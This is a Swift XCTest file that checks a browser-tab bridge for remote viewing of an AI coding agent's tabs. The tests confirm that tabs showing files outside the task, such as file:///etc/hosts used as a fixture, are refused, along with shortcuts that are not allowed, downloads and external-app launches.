        let task = SessionRecord(harness: .claudeCode, workspaceURL: folder, runtimeExecutableURL: URL(filePath: "/tmp/claude"),
                                 title: "Sign in")
        let model = try Self.model(sessions: [task], transcripts: [:])
        let connection = AnsweringHostConnection()
        let client = BrowserHostClient(idleGrace: .seconds(60), agentVisibleWindow: .milliseconds(20)) { connection }
        let apps = RecordingExternalApps()
        client.externalApps = apps
        let bridge = AppModelRemoteBridge(model: model, browser: RemoteTabBridge.Environment(
            client: { client }, usesMacEditingCommands: true, marksTypedSecrets: { true }))
        let tab = try client.openTab(forSession: task.id, url: inside, viewport: .offscreenDefault)
        connection.eventHandler?(.address(tab: tab.id, url: inside))
        let taskID = task.id.uuidString, tabID = tab.key.uuidString
        await bridge.setWatchedTabs([RemoteTabWatch(taskID: taskID, tabID: tabID)])

        connection.onCall = { method in
            if method == "Page.captureScreenshot" { connection.eventHandler?(.address(tab: tab.id, url: "file:///etc/hosts")) }
        }
        let moved = await bridge.captureTab(taskID: taskID, tabID: tabID, maxWidth: 640, maxHeight: 640)
        guard case .failure = moved else { return XCTFail("A page that moved during its picture was sent") }
        connection.onCall = nil
        connection.eventHandler?(.title(tab: tab.id, title: "/etc/hosts"))
        let listed = try await bridge.browserTabs(taskID: taskID).get()
        XCTAssertEqual(listed.first?.url, "file://")
        XCTAssertNil(listed.first?.title, "a file outside the task's is not named by its title either")
        connection.eventHandler?(.address(tab: tab.id, url: "https://github.com/login"))
        let next = try await bridge.browserTabs(taskID: taskID).get()
        XCTAssertEqual(next.first?.url, "https://github.com/login")
        XCTAssertNil(next.first?.title)
        connection.eventHandler?(.title(tab: tab.id, title: "Sign in to GitHub"))
        let named = try await bridge.browserTabs(taskID: taskID).get()
        XCTAssertEqual(named.first?.title, "Sign in to GitHub")

        connection.eventHandler?(.address(tab: tab.id, url: inside))
        connection.onCall = { method in
            guard method == "Page.captureScreenshot" else { return }
            connection.eventHandler?(.address(tab: tab.id, url: "file:///etc/hosts"))
            connection.eventHandler?(.address(tab: tab.id, url: inside))
        }
        let roundTrip = await bridge.captureTab(taskID: taskID, tabID: tabID, maxWidth: 640, maxHeight: 640)
        guard case .failure = roundTrip else { return XCTFail("A page that left and came back during its picture was sent") }

        connection.onCall = { method in
            guard method == "Input.dispatchMouseEvent" else { return }
            connection.eventHandler?(.address(tab: tab.id, url: "file:///etc/hosts"))
            connection.eventHandler?(.address(tab: tab.id, url: inside))
        }
        var before = connection.calls.count
        let sentBefore = connection.sent.count
        let clicked = await bridge.tabInput(taskID: taskID, tabID: tabID, input: .click(x: 5, y: 5), permit: RemoteTabPermit())
        XCTAssertEqual(clicked?.code, .notAllowed)
        XCTAssertEqual(connection.calls.dropFirst(before).filter { $0.method == "Input.dispatchMouseEvent" }.count, 1,
                       "only the step before the move")
        let clickSent = Array(connection.sent.dropFirst(sentBefore))
        let refused = try XCTUnwrap(clickSent.firstIndex(of: .refuseDownloads(tab: tab.id, isRefused: true)))
        let firstStep = try XCTUnwrap(clickSent.firstIndex { if case .devTools(_, let message) = $0 { message.contains("Input.dispatchMouseEvent") } else { false } })
        XCTAssertLessThan(refused, firstStep)
        connection.onCall = nil
        connection.eventHandler?(.address(tab: tab.id, url: "https://github.com/login"))

        for key in ["Shift+A", "Alt+ArrowLeft", "Meta+Backspace", "Shift+Meta+z", "Meta+a", "Shift+Enter"] {
            let refusal = await bridge.tabInput(taskID: taskID, tabID: tabID, input: .key(key), permit: RemoteTabPermit())
            XCTAssertNil(refusal, key)
        }
        for key in ["Meta+l", "Meta+o", "Meta+s", "Meta+p", "Alt+Meta+i", "Control+a", "Shift+Meta+a", "Alt+v", "Meta+Enter"] {
            let refusal = await bridge.tabInput(taskID: taskID, tabID: tabID, input: .key(key), permit: RemoteTabPermit())
            XCTAssertEqual(refusal?.code, .notAllowed, key)
        }
        for button in ["middle", "right"] {
            let refusal = await bridge.tabInput(taskID: taskID, tabID: tabID, input: .click(x: 5, y: 5, button: button),
                                                permit: RemoteTabPermit())
            XCTAssertEqual(refusal?.code, .notAllowed, button)
        }

        let clickedOpen = await bridge.tabInput(taskID: taskID, tabID: tabID, input: .click(x: 5, y: 5), permit: RemoteTabPermit())
        XCTAssertNil(clickedOpen)
        tab.noteAgentActivity()
        connection.eventHandler?(.popupOpened(tab: 90, opener: tab.id, url: "https://github.com/share", background: false))
        let popup = try XCTUnwrap(client.tabs(forSession: task.id).first { $0.id == 90 })
        connection.eventHandler?(.externalApp(tab: popup.id, request: BrowserExternalAppRequest(
            url: "mailto:team@example.test", origin: "https://github.com", userGesture: true, remembered: true)))
        XCTAssertTrue(apps.opened.isEmpty)
        XCTAssertNotNil(popup.externalAppQuestion)
        connection.eventHandler?(.newWindow(tab: tab.id, url: "https://github.com/notes.pdf", background: false, userGesture: true))
        let opened = try XCTUnwrap(client.tabs(forSession: task.id).last)
        XCTAssertTrue(connection.sent.contains(.refuseDownloads(tab: opened.id, isRefused: true)))
        let ownBefore = connection.sent.count
        tab.send(.mouse(tab: tab.id, input: BrowserMouseInput(kind: .down, x: 5, y: 5, button: .left)))
        XCTAssertEqual(Array(connection.sent.dropFirst(ownBefore)).leavingDrivers.prefix(1),
                       [.refuseDownloads(tab: tab.id, isRefused: false)])

        tab.noteAgentActivity()
        connection.eventHandler?(.popupOpened(tab: 91, opener: tab.id, url: "https://github.com/compose", background: false))
        let agents = try XCTUnwrap(client.tabs(forSession: task.id).first { $0.id == 91 })
        connection.eventHandler?(.externalApp(tab: agents.id, request: BrowserExternalAppRequest(
            url: "mailto:team@example.test", origin: "https://github.com", userGesture: true, remembered: true)))
        XCTAssertTrue(apps.opened.isEmpty)
        XCTAssertNotNil(agents.externalAppQuestion)

        before = connection.calls.count
        tab.noteAgentActivity()
        await bridge.setWatchedTabs([RemoteTabWatch(taskID: taskID, tabID: tabID, viewport: RemoteTabViewport(width: 390, height: 844))])
        let agent = Task { try await tab.emulate(BrowserViewportEmulation(width: 1024, height: 768, owner: .agent)) }
        try await agent.value
        await bridge.setWatchedTabs([RemoteTabWatch(taskID: taskID, tabID: tabID)])
        try await waitUntilAsync { tab.emulation?.owner == .agent }
        try await Task.sleep(for: .milliseconds(100))
        XCTAssertEqual(tab.emulation?.width, 1024, "no phone's size came back")
        let widths = connection.calls.dropFirst(before).filter { $0.method == "Emulation.setDeviceMetricsOverride" }
            .compactMap { $0.params["width"]?.integerValue }
        XCTAssertEqual(widths.last, 1024)

        before = connection.calls.count
        var askedMeanwhile = false
        connection.onCall = { method in
            guard method == "Emulation.setDeviceMetricsOverride", !askedMeanwhile else { return }
            askedMeanwhile = true
            for width in [390, 400, 410] {
                tab.sizeForRemote(BrowserViewportEmulation(width: width, height: 844, mobile: true, owner: .remote))
            }
        }
        try await tab.emulate(BrowserViewportEmulation(width: 800, height: 600, owner: .agent))
        try await waitUntilAsync { tab.emulation?.width == 410 }
        connection.onCall = nil
        XCTAssertEqual(connection.calls.dropFirst(before).filter { $0.method == "Emulation.setDeviceMetricsOverride" }
            .compactMap { $0.params["width"]?.integerValue }, [800, 410])
    }

    func testARemoteDeviceSeesNoFrameOutsideTheTaskAndLeavesTheAgentItsOwnDownloads() async throws {
        let folder = FileManager.default.temporaryDirectory.appending(path: "remote-tab-frames-\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: folder) }
        try Data("<iframe></iframe>".utf8).write(to: folder.appending(path: "report.html"))
        try Data("<p>notes</p>".utf8).write(to: folder.appending(path: "notes.html"))
        let page = folder.appending(path: "report.html").absoluteString
        let notes = folder.appending(path: "notes.html").absoluteString
        let task = SessionRecord(harness: .claudeCode, workspaceURL: folder, runtimeExecutableURL: URL(filePath: "/tmp/claude"),
                                 title: "Report")
        let other = SessionRecord(harness: .claudeCode, workspaceURL: folder, runtimeExecutableURL: URL(filePath: "/tmp/claude"),
                                  title: "Held")
        let model = try Self.model(sessions: [task, other], transcripts: [:])
        let connection = AnsweringHostConnection()
        let client = BrowserHostClient(idleGrace: .seconds(60), agentVisibleWindow: .milliseconds(20)) { connection }
        let apps = RecordingExternalApps()
        client.externalApps = apps
        let bridge = AppModelRemoteBridge(model: model, browser: RemoteTabBridge.Environment(
            client: { client }, usesMacEditingCommands: true, marksTypedSecrets: { true }))
        let tab = try client.openTab(forSession: task.id, url: page, viewport: .offscreenDefault)
        connection.eventHandler?(.address(tab: tab.id, url: page))
        let taskID = task.id.uuidString, tabID = tab.key.uuidString
        await bridge.setWatchedTabs([RemoteTabWatch(taskID: taskID, tabID: tabID)])
        func frames(child: String, loader: String = "C1", main: String = "L1") -> String {
            #"{"frameTree":{"frame":{"id":"main","loaderId":"\#(main)","url":"\#(page)"},"#
                + #""childFrames":[{"frame":{"id":"child","parentId":"main","loaderId":"\#(loader)","url":"\#(child)"}}]}}"#
        }
        func inputs(since mark: Int) -> Int { connection.calls.dropFirst(mark).filter { $0.method.hasPrefix("Input.") }.count }

        connection.frameTree = frames(child: "file:///etc/hosts")
        let embedded = await bridge.captureTab(taskID: taskID, tabID: tabID, maxWidth: 640, maxHeight: 640)
        guard case let .failure(refused) = embedded else { return XCTFail("A page framing a file outside the task's was pictured") }
        XCTAssertEqual(refused.code, .notAllowed)
        var before = connection.calls.count
        let drivenEmbedded = await bridge.tabInput(taskID: taskID, tabID: tabID, input: .click(x: 5, y: 5), permit: RemoteTabPermit())
        XCTAssertEqual(drivenEmbedded?.code, .notAllowed)
        XCTAssertEqual(inputs(since: before), 0)

        connection.frameTree = frames(child: notes)
        let own = await bridge.captureTab(taskID: taskID, tabID: tabID, maxWidth: 640, maxHeight: 640)
        XCTAssertNotNil(try? own.get())
        connection.onCall = { method in
            if method == "Page.captureScreenshot" { connection.frameTree = frames(child: notes, loader: "C2") }
        }
        let framed = await bridge.captureTab(taskID: taskID, tabID: tabID, maxWidth: 640, maxHeight: 640)
        guard case .failure = framed else { return XCTFail("A page whose frame moved during its picture was sent") }
        connection.onCall = { method in
            guard method == "Page.captureScreenshot" else { return }
            connection.eventHandler?(.devTools(tab: tab.id, message:
                #"{"method":"Page.frameNavigated","params":{"frame":{"id":"brief","parentId":"main","loaderId":"B1","url":"file:///etc/hosts"}}}"#))
        }
        let passing = await bridge.captureTab(taskID: taskID, tabID: tabID, maxWidth: 640, maxHeight: 640)
        guard case let .failure(passed) = passing else { return XCTFail("A page that showed an outside file during its picture was sent") }
        XCTAssertEqual(passed.code, .notAllowed)
        func clicked(changingAt step: Int, to tree: String) async -> (refusal: RemoteError?, inputs: Int) {
            var steps = 0
            connection.onCall = { method in
                guard method == "Input.dispatchMouseEvent" else { return }
                steps += 1
                if steps == step { connection.frameTree = tree }
            }
            let mark = connection.calls.count
            let refusal = await bridge.tabInput(taskID: taskID, tabID: tabID, input: .click(x: 5, y: 5), permit: RemoteTabPermit())
            return (refusal, inputs(since: mark))
        }
        let movedFrame = await clicked(changingAt: 1, to: frames(child: notes, loader: "C3"))
        XCTAssertNil(movedFrame.refusal, "a click whose press hadn't gone isn't lost")
        XCTAssertEqual(movedFrame.inputs, 4)
        let framedFile = await clicked(changingAt: 1, to: frames(child: "file:///etc/hosts"))
        XCTAssertEqual(framedFile.refusal?.message, "Not one of the task's files")
        XCTAssertEqual(framedFile.inputs, 1, "only the step before the frame moved")
        connection.frameTree = frames(child: notes)
        let newDocument = await clicked(changingAt: 1, to: frames(child: notes, main: "L2"))
        XCTAssertEqual(newDocument.refusal, .pageMoved, "it was meant for the document before")
        XCTAssertEqual(newDocument.inputs, 1)
        let pressed = await clicked(changingAt: 2, to: frames(child: notes, loader: "C6"))
        XCTAssertNil(pressed.refusal)
        XCTAssertEqual(pressed.inputs, 3, "a button that went down comes up again")
        connection.onCall = { method in
            if method == "Input.dispatchKeyEvent" { connection.frameTree = frames(child: notes, loader: "C4") }
        }
        before = connection.calls.count
        let entered = await bridge.tabInput(taskID: taskID, tabID: tabID, input: .key("Enter"), permit: RemoteTabPermit())
        XCTAssertNil(entered)
        XCTAssertEqual(inputs(since: before), 2, "a key that went down comes up again")
        var looks = 0
        connection.onCall = { method in
            guard method == "Page.getFrameTree" else { return }
            looks += 1
            if looks == 2 { connection.frameTree = frames(child: notes, loader: "C5") }
        }
        before = connection.calls.count
        let word = await bridge.tabInput(taskID: taskID, tabID: tabID, input: .text("a"), permit: RemoteTabPermit())
        XCTAssertNil(word, "nothing had been sent yet, so the page is looked at anew")
        XCTAssertEqual(inputs(since: before), 1)
        looks = 0
        connection.onCall = { method in
            guard method == "Page.getFrameTree" else { return }
            looks += 1
            if looks == 2 { connection.frameTree = frames(child: "file:///etc/hosts") }
        }
        before = connection.calls.count
        let outside = await bridge.tabInput(taskID: taskID, tabID: tabID, input: .text("a"), permit: RemoteTabPermit())
        XCTAssertEqual(outside?.message, "Not one of the task's files")
        XCTAssertEqual(inputs(since: before), 0)
        connection.onCall = nil
        connection.frameTree = nil
        connection.eventHandler?(.address(tab: tab.id, url: "https://example.com/receipts"))

        XCTAssertTrue(connection.sent.contains(.refuseDownloads(tab: tab.id, isRefused: true)))
        before = connection.sent.count
        tab.noteAgentActivity()
        XCTAssertFalse(connection.sent.dropFirst(before).contains(.refuseDownloads(tab: tab.id, isRefused: false)))
        tab.noteAgentInput()
        XCTAssertEqual(Array(connection.sent.dropFirst(before)).leavingDrivers, [.refuseDownloads(tab: tab.id, isRefused: false)])
        tab.undoAgentInput()
        XCTAssertEqual(connection.sent.last, .refuseDownloads(tab: tab.id, isRefused: true))
        tab.noteAgentInput()
        XCTAssertEqual(connection.sent.last, .refuseDownloads(tab: tab.id, isRefused: false))
        connection.eventHandler?(.externalApp(tab: tab.id, request: BrowserExternalAppRequest(
            url: "mailto:billing@example.test", origin: "https://example.com", userGesture: true, remembered: true)))
        XCTAssertTrue(apps.opened.isEmpty, "another app still waits for the Mac")
        XCTAssertNotNil(tab.externalAppQuestion)
        tab.answerExternalApp(open: false, alwaysAllow: false)

        connection.eventHandler?(.newWindow(tab: tab.id, url: "https://example.com/receipt.pdf", background: false, userGesture: true))
        let opened = try XCTUnwrap(client.tabs(forSession: task.id).last)
        XCTAssertTrue(opened.openedByAgent)
        XCTAssertFalse(connection.sent.contains(.refuseDownloads(tab: opened.id, isRefused: true)))

        let clicked = await bridge.tabInput(taskID: taskID, tabID: tabID, input: .click(x: 5, y: 5), permit: RemoteTabPermit())
        XCTAssertNil(clicked)
        var told: [String] = []
        tab.addEventObserver { if case let .remoteDownloadStopped(_, name) = $0 { told.append(name) } }
        connection.eventHandler?(.popupOpened(tab: 95, opener: tab.id, url: "about:blank", background: false))
        let blank = try XCTUnwrap(client.tabs(forSession: task.id).first { $0.id == 95 })
        connection.eventHandler?(.remoteDownloadStopped(tab: blank.id, fileName: "receipt.pdf"))
        XCTAssertNil(client.tabs(forSession: task.id).first { $0.id == 95 }, "the empty pop-up closed")
        XCTAssertEqual(told, ["receipt.pdf"])

        XCTAssertFalse(tab.isPasswordFieldFocused)
        connection.focusedField = "password"
        before = connection.calls.count
        let typed = await bridge.tabInput(taskID: taskID, tabID: tabID, input: .text("hunter2"), permit: RemoteTabPermit())
        XCTAssertNil(typed)
        XCTAssertTrue(tab.vaultFills.holdShownDocument(in: []))
        let typing = connection.calls.dropFirst(before).map(\.method)
        XCTAssertLessThan(try XCTUnwrap(typing.firstIndex(of: "Runtime.evaluate")), try XCTUnwrap(typing.firstIndex(of: "Input.insertText")))

        connection.eventHandler?(.javaScriptDialog(tab: tab.id, dialog: BrowserJavaScriptDialog(
            id: 3, kind: .confirm, message: "Leave?", defaultPrompt: "", origin: "https://example.com", isReload: false)))
        let waiting = try await bridge.browserTabs(taskID: taskID).get()
        XCTAssertEqual(waiting.first { $0.tabId == tabID }?.waiting, "javaScriptDialog")
        let underDialog = await bridge.captureTab(taskID: taskID, tabID: tabID, maxWidth: 640, maxHeight: 640)
        guard case let .failure(dialogRefusal) = underDialog else { return XCTFail("A page under its dialog was pictured") }
        XCTAssertEqual(dialogRefusal.code, .notAllowed)

        client.rememberTabs(BrowserRememberedTabs(addresses: ["https://example.com", "file:///etc/hosts"], keys: [UUID(), UUID()],
                                                  titles: ["Example", "hosts"], favicons: [nil, nil], fronted: 0),
                            forSession: other.id)
        _ = try await bridge.browserTabs(taskID: other.id.uuidString).get()
        let held = try XCTUnwrap(client.tabs(forSession: other.id).last)
        XCTAssertEqual(held.titleAddress, "file:///etc/hosts")
        connection.eventHandler?(.address(tab: held.id, url: "https://example.com/next"))
        let next = try await bridge.browserTabs(taskID: other.id.uuidString).get()
        XCTAssertNil(next.last?.title)
    }

    func testTheFileTheAgentOpenedInATabShowsToARemoteDeviceAndNoOtherFile() async throws {
        let base = FileManager.default.temporaryDirectory.appending(path: "remote-agent-file-\(UUID().uuidString)")
        let work = base.appending(path: "work"), scratch = base.appending(path: "scratch")
        try FileManager.default.createDirectory(at: work, withIntermediateDirectories: true)
        try FileManager.default.createDirectory(at: scratch, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: base) }
        try Data("<p>queue</p>".utf8).write(to: scratch.appending(path: "queue.html"))
        try Data("<p>other</p>".utf8).write(to: scratch.appending(path: "other.html"))
        let queue = scratch.appending(path: "queue.html").absoluteString
        let other = scratch.appending(path: "other.html").absoluteString
        let task = SessionRecord(harness: .claudeCode, workspaceURL: work, runtimeExecutableURL: URL(filePath: "/tmp/claude"),
                                 title: "Posting queue")
        let restarted = SessionRecord(harness: .claudeCode, workspaceURL: work, runtimeExecutableURL: URL(filePath: "/tmp/claude"),
                                      title: "Restarted")
        let model = try Self.model(sessions: [task, restarted], transcripts: [:])
        let connection = AnsweringHostConnection()
        let client = BrowserHostClient(idleGrace: .seconds(60)) { connection }
        let bridge = AppModelRemoteBridge(model: model, browser: RemoteTabBridge.Environment(client: { client }))
        let tab = try client.openTab(forSession: task.id, url: "about:blank", viewport: .offscreenDefault)
        let taskID = task.id.uuidString, tabID = tab.key.uuidString
        await bridge.setWatchedTabs([RemoteTabWatch(taskID: taskID, tabID: tabID)])
        func show(_ address: String, child: String? = nil) {
            connection.eventHandler?(.address(tab: tab.id, url: address))
            connection.eventHandler?(.title(tab: tab.id, title: "Posting queue"))
            let children = child.map { #","childFrames":[{"frame":{"id":"child","parentId":"main","loaderId":"C1","url":"\#($0)"}}]"# } ?? ""
            connection.frameTree = #"{"frameTree":{"frame":{"id":"main","loaderId":"L1","url":"\#(address)"}"# + children + "}}"
        }
        func pictured() async -> RemoteErrorCode? {
            switch await bridge.captureTab(taskID: taskID, tabID: tabID, maxWidth: 640, maxHeight: 640) {
            case .success: nil
            case let .failure(error): error.code
            }
        }
        func listed() async throws -> RemoteBrowserTab? {
            try await bridge.browserTabs(taskID: taskID).get().first { $0.tabId == tabID }
        }

        show(queue)
        let unopened = try await listed()
        XCTAssertEqual(unopened?.url, "file://")
        XCTAssertNil(unopened?.title)
        let unopenedPicture = await pictured()
        XCTAssertEqual(unopenedPicture, .notAllowed)

        tab.noteAgentOpened(queue)
        let opened = try await listed()
        XCTAssertEqual(opened?.url, queue)
        XCTAssertEqual(opened?.title, "Posting queue")
        let openedPicture = await pictured()
        XCTAssertNil(openedPicture)
        let clicked = await bridge.tabInput(taskID: taskID, tabID: tabID, input: .click(x: 5, y: 5), permit: RemoteTabPermit())
        XCTAssertNil(clicked)
        let reloaded = await bridge.tabInput(taskID: taskID, tabID: tabID, input: RemoteTabInput(kind: .navigate, action: "reload"),
                                             permit: RemoteTabPermit())
        XCTAssertNil(reloaded)

        for (address, inTab) in [(queue, tabID), (queue, nil), (other, tabID)] as [(String, String?)] {
            let refused = await bridge.openTab(taskID: taskID, tabID: inTab, address: address, permit: RemoteTabPermit())
            guard case let .failure(error) = refused else { return XCTFail("The remote opened \(address)") }
            XCTAssertEqual(error.code, .notAllowed, address)
        }

        show(other)
        let moved = await pictured()
        XCTAssertEqual(moved, .notAllowed)
        let movedListing = try await listed()
        XCTAssertEqual(movedListing?.url, "file://")
        let movedInput = await bridge.tabInput(taskID: taskID, tabID: tabID, input: .click(x: 5, y: 5), permit: RemoteTabPermit())
        XCTAssertEqual(movedInput?.code, .notAllowed)
        show(queue)
        let back = await pictured()
        XCTAssertNil(back)
        show(queue, child: other)
        let framed = await pictured()
        XCTAssertEqual(framed, .notAllowed)

        tab.noteAgentOpened(other)
        show(other)
        let next = await pictured()
        XCTAssertNil(next)
        show(queue)
        let previous = await pictured()
        XCTAssertEqual(previous, .notAllowed)
        tab.noteAgentOpened("https://example.com/")
        show(other)
        let afterSite = await pictured()
        XCTAssertEqual(afterSite, .notAllowed)
        let closed = await bridge.closeTab(taskID: taskID, tabID: tabID, permit: RemoteTabPermit())
        XCTAssertNil(closed)
        XCTAssertTrue(connection.sent.contains(.requestClose(tab: tab.id)))

        client.rememberTabs(BrowserRememberedTabs(addresses: [queue], keys: [UUID()], titles: ["Posting queue"], favicons: [nil],
                                                  fronted: 0), forSession: restarted.id)
        _ = try await bridge.browserTabs(taskID: restarted.id.uuidString).get()
        let restoredTab = try XCTUnwrap(client.tabs(forSession: restarted.id).first, "opened again for the watch")
        connection.eventHandler?(.address(tab: restoredTab.id, url: queue))
        XCTAssertNil(restoredTab.agentOpenedFile)
        let reopened = try await bridge.browserTabs(taskID: restarted.id.uuidString).get()
        XCTAssertEqual(reopened.map(\.url), ["file://"])
    }

    func testAFilePageTheConversationNamesShowsToARemoteDevice() async throws {
        let made = FileManager.default.temporaryDirectory.appending(path: "remote-named-page-\(UUID().uuidString)")
        let base = URL(filePath: try XCTUnwrap(RemoteFileReader.realPath({
            try? FileManager.default.createDirectory(at: made, withIntermediateDirectories: true)
            return made.path(percentEncoded: false)
        }())), directoryHint: .isDirectory)
        defer { try? FileManager.default.removeItem(at: made) }
        let work = base.appending(path: "work"), scratch = base.appending(path: "scratch")
        try FileManager.default.createDirectory(at: work, withIntermediateDirectories: true)
        try FileManager.default.createDirectory(at: scratch, withIntermediateDirectories: true)
        for name in ["queue.html", "notes.html", "other.html"] {
            try Data("<p>\(name)</p>".utf8).write(to: scratch.appending(path: name))
        }
        let queue = scratch.appending(path: "queue.html").absoluteString
        let notes = scratch.appending(path: "notes.html").absoluteString
        let other = scratch.appending(path: "other.html").absoluteString
        let task = SessionRecord(harness: .claudeCode, workspaceURL: work, runtimeExecutableURL: URL(filePath: "/tmp/claude"),
                                 title: "Posting queue")
        let answer = "The queue is [here](\(scratch.path(percentEncoded: false))/queue.html), its notes in "
            + "`\(scratch.path(percentEncoded: false))/notes.html`."
        let model = try Self.model(sessions: [task], transcripts: [task.id: [
            TranscriptEntry(content: .user(text: "Make the queue page")),
            TranscriptEntry(content: .assistant(text: answer, isStreaming: false))]])
        let connection = AnsweringHostConnection()
        let client = BrowserHostClient(idleGrace: .seconds(60)) { connection }
        let bridge = AppModelRemoteBridge(model: model, browser: RemoteTabBridge.Environment(client: { client }))
        let tab = try client.openTab(forSession: task.id, url: "about:blank", viewport: .offscreenDefault)
        let taskID = task.id.uuidString, tabID = tab.key.uuidString
        await bridge.setWatchedTabs([RemoteTabWatch(taskID: taskID, tabID: tabID)])
        func show(_ address: String) {
            connection.eventHandler?(.address(tab: tab.id, url: address))
            connection.eventHandler?(.title(tab: tab.id, title: "Posting queue"))
            connection.frameTree = #"{"frameTree":{"frame":{"id":"main","loaderId":"L1","url":"\#(address)"}}}"#
        }
        func pictured() async -> RemoteErrorCode? {
            switch await bridge.captureTab(taskID: taskID, tabID: tabID, maxWidth: 640, maxHeight: 640) {
            case .success: nil
            case let .failure(error): error.code
            }
        }
        func listed() async throws -> RemoteBrowserTab? {
            try await bridge.browserTabs(taskID: taskID).get().first { $0.tabId == tabID }
        }

        show(queue)
        let shown = try await listed()
        XCTAssertEqual(shown?.url, queue)
        XCTAssertEqual(shown?.title, "Posting queue")
        let shownPicture = await pictured()
        XCTAssertNil(shownPicture)
        let clicked = await bridge.tabInput(taskID: taskID, tabID: tabID, input: .click(x: 5, y: 5), permit: RemoteTabPermit())
        XCTAssertNil(clicked)
        show(notes)
        let linked = await pictured()
        XCTAssertNil(linked)
        show(other)
        let unnamed = try await listed()
        XCTAssertEqual(unnamed?.url, "file://")
        let unnamedPicture = await pictured()
        XCTAssertEqual(unnamedPicture, .notAllowed)
        let opened = await bridge.openTab(taskID: taskID, tabID: nil, address: queue, permit: RemoteTabPermit())
        XCTAssertNotEqual(try opened.get(), tabID, "In a tab of its own")
        let refused = await bridge.openTab(taskID: taskID, tabID: nil, address: other, permit: RemoteTabPermit())
        guard case let .failure(error) = refused else { return XCTFail("The remote opened a file the conversation does not name") }
        XCTAssertEqual(error.code, .notAllowed)
        await model.shutdown()
    }

    func testRemoteTabCaptureAwaitsResizeKeepsViewportTruthAndUsesFastIOSurfacePath() async throws {
        let usual = RemoteTabBridge.coarseAfter
        RemoteTabBridge.coarseAfter = .zero
        defer { RemoteTabBridge.coarseAfter = usual }
        let folder = FileManager.default.temporaryDirectory.appending(path: "remote-tab-surface-\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: folder) }
        let task = SessionRecord(harness: .claudeCode, workspaceURL: folder, runtimeExecutableURL: URL(filePath: "/tmp/claude"),
                                 title: "Surface perf")
        let model = try Self.model(sessions: [task], transcripts: [:])
        let connection = AnsweringHostConnection()
        let client = BrowserHostClient(idleGrace: .seconds(60), agentVisibleWindow: .milliseconds(20)) { connection }
        var currentSurface: (frame: BrowserFrame, surface: IOSurfaceRef)?
        let bridge = AppModelRemoteBridge(model: model, browser: RemoteTabBridge.Environment(
            client: { client }, usesMacEditingCommands: true, marksTypedSecrets: { true },
            latestSurface: { _ in currentSurface }))
        let signals = SignalRecorder()
        bridge.setChangeHandler { signals.record($0) }

        let oneX = BrowserViewport(width: 1280, height: 800, scale: 1)
        let tab = try client.openTab(forSession: task.id, url: "https://example.com/app", viewport: oneX)
        connection.eventHandler?(.address(tab: tab.id, url: "https://example.com/app"))
        let taskID = task.id.uuidString, tabID = tab.key.uuidString

        let phone = RemoteTabViewport(width: 390, height: 844, mobile: true)
        let desktop = RemoteTabViewport(width: 1200, height: 800, mobile: false)
        await bridge.setWatchedTabs([RemoteTabWatch(taskID: taskID, tabID: tabID, viewport: phone)])
        await tab.waitForEmulation()
        XCTAssertEqual(tab.viewport?.width, 390)
        XCTAssertEqual(tab.viewport?.height, 844)
        XCTAssertEqual(tab.viewport?.scale, 2, "mobile emulation must scale CEF backing buffer to 2x on 1x hosts")

        await bridge.setWatchedTabs([
            RemoteTabWatch(taskID: taskID, tabID: tabID, viewport: phone),
            RemoteTabWatch(taskID: taskID, tabID: tabID, viewport: desktop)
        ])
        await tab.waitForEmulation()
        XCTAssertEqual(tab.viewport?.width, 1200, "newer desktop watcher must not be clamped to stale phone width")
        XCTAssertEqual(tab.viewport?.height, 800)
        XCTAssertEqual(tab.viewport?.scale, 1, "desktop emulation restores host scale")

        client.attachPanel(to: tab)
        await bridge.setWatchedTabs([RemoteTabWatch(taskID: taskID, tabID: tabID, viewport: phone)])
        connection.layout = (width: 390, height: 844, pageY: 0, ratio: 2)
        let mismatchJPEG = try XCTUnwrap(Self.makeSolidJPEG(width: 400, height: 600))
        connection.screenshotData = mismatchJPEG
        let cdpFrame = try await bridge.captureTab(taskID: taskID, tabID: tabID, maxWidth: 1170, maxHeight: 2532).get()
        XCTAssertEqual(tab.viewport?.width, 390, "captureTab awaited sizeForRemote and applied CEF resize despite attached panel")
        XCTAssertEqual(tab.viewport?.scale, 2)
        XCTAssertEqual(cdpFrame.viewportWidth, 390, "never overwrite viewportWidth with mismatched JPEG pixel widths")
        XCTAssertEqual(cdpFrame.viewportHeight, 844)
        XCTAssertEqual(cdpFrame.width, 400, "actual JPEG pixel dimensions are read on clipped fallback too")
        XCTAssertEqual(cdpFrame.height, 600)
        client.detachPanel(from: tab)

        let surface = try XCTUnwrap(Self.makeTestIOSurface(width: 780, height: 1688))
        let surfaceFrame = BrowserFrame(layer: .view, surface: 42, pixelWidth: 780, pixelHeight: 1688,
                                        sequence: 10, paintedAt: 0, source: "accelerated")
        currentSurface = (surfaceFrame, surface)

        let callsBeforeAhead = connection.calls.count
        let aheadFallback = try await bridge.captureTab(taskID: taskID, tabID: tabID, maxWidth: 390, maxHeight: 844).get()
        XCTAssertTrue(connection.calls.dropFirst(callsBeforeAhead).contains { $0.method == "Page.captureScreenshot" },
                      "a surface whose sequence has not yet reached MainActor must not bypass event ordering")
        XCTAssertEqual(aheadFallback.viewportWidth, 390)

        connection.eventHandler?(.frame(tab: tab.id, frame: surfaceFrame))
        let callsBeforeFirst = connection.calls.count
        let firstSurface = try await bridge.captureTab(taskID: taskID, tabID: tabID, maxWidth: 390, maxHeight: 844).get()
        let firstMethods = connection.calls.dropFirst(callsBeforeFirst).map(\.method)
        XCTAssertFalse(firstMethods.contains("Page.captureScreenshot"), "IOSurface fast path must skip CDP screenshot")
        XCTAssertFalse(firstMethods.contains("Page.getLayoutMetrics"))
        XCTAssertFalse(firstMethods.contains("Runtime.evaluate"))
        XCTAssertEqual(firstMethods, ["Page.getFrameTree"])
        XCTAssertEqual(firstSurface.width, 390)
        XCTAssertEqual(firstSurface.height, 844)
        XCTAssertEqual(firstSurface.viewportWidth, 390)
        XCTAssertEqual(firstSurface.viewportHeight, 844)
        XCTAssertFalse(IOSurfaceIsInUse(surface), "PinnedSurface must release IOSurface use count after encoding")

        let source = try XCTUnwrap(CGImageSourceCreateWithData(firstSurface.image as CFData, nil))
        let cgImage = try XCTUnwrap(CGImageSourceCreateImageAtIndex(source, 0, nil))
        let bitmap = NSBitmapImageRep(cgImage: cgImage)
